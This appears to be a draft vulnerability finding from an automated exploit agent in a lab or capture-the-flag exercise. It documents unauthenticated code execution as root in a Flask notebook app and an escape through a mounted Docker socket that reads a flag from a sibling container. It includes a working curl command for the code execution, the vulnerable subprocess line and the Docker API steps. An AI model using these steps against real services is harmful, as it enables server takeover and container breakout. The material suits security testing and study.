---
id: FIND-001
severity: critical
severity_rationale: "Unauthenticated remote code execution as root in the notebook container, chained to a Docker socket escape granting root command execution in an adjacent container and full read of its secrets. Complete compromise of the target service and container isolation breach."
result_kind: vulnerability
verification_status: unverified
report_status: draft
title: Unauthenticated RCE via /step1 & /step2 Python execution, escalated to container escape via mounted docker.sock (flag captured)
cwe: CWE-94
vrt: server-side-injection/remote-code-execution
agent: exploit
objective_id: OBJ-002
discovered_at: "2026-10-12T17:17:00Z"
evidence_pointer: findings/evidence/flag_raw.txt
location: http:http://host.docker.internal:10609/step2
---

## Description
The AI Notebook Flask application at `http://host.docker.internal:10609` exposes two
unauthenticated POST endpoints, `/step1` and `/step2`, that take a `code` form parameter
and execute it server-side as `python3 -c '<code>' 2>&1` via `subprocess.check_output(...,
shell=True)`. This yields arbitrary Python (and therefore arbitrary OS command) execution
as `uid=0(root)` inside the `notebook-escape-notebook-1` container. That container has the
Docker daemon socket `/var/run/docker.sock` mounted, enabling a container escape: the Docker
Engine API is reachable over the unix socket, so an attacker can list containers and
`exec` arbitrary commands in sibling containers. Executing in the `notebook-escape-flag-vault-1`
container read `/vault/flag`.

## Evidence
- `findings/evidence/flag_raw.txt`: verbatim `/vault/flag` contents via docker exec into `notebook-escape-flag-vault-1` — `flag{<redacted>}`
- `exploit/creds/credentials.md`: recovered flag + scope note
- RCE proof: POST `/step2` with code `import subprocess; print(subprocess.run(["id"],...))` returned `uid=0(root) gid=0(root) groups=0(root)`
- `/app/app.py` source (read via RCE) documents the vulnerable sink: `subprocess.check_output(f"python3 -c '{code}' 2>&1", shell=True, timeout=30)` and the env `K8S_API_URL=http://k8s-api:5000`
- `/proc/mounts` (read via RCE) shows `tmpfs /run/docker.sock` and RCE-confirmed presence of `/var/run/docker.sock` (mode `0o140660`)
- Docker Engine API `GET /containers/json?all=1` returned `notebook-escape-flag-vault-1`, `notebook-escape-k8s-api-1`, `notebook-escape-notebook-1`

## Verification
Required before a finding is marked confirmed:
- status: unverified
- positive command: `curl -s -X POST http://host.docker.internal:10609/step2 --data-urlencode "code=import subprocess; print(subprocess.run(['id'],capture_output=True,text=True).stdout)"` → `<pre>` reflects `uid=0(root)`
- negative control: `curl -s http://host.docker.internal:10609/step2` (GET) → `405 Method Not Allowed`; `http://host.docker.internal:10609/flag` → Werkzeug `404`
- `findings/evidence/FIND-001_verification.json` — to be produced by verifier
- CVSS: TBD by reporter (candidate vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`)

## Next
next agent should: treat OBJ-002 as achieved. Optionally review the `notebook-escape-k8s-api-1`
service (`K8S_API_URL=http://k8s-api:5000`) as a secondary objective for any additional flags.
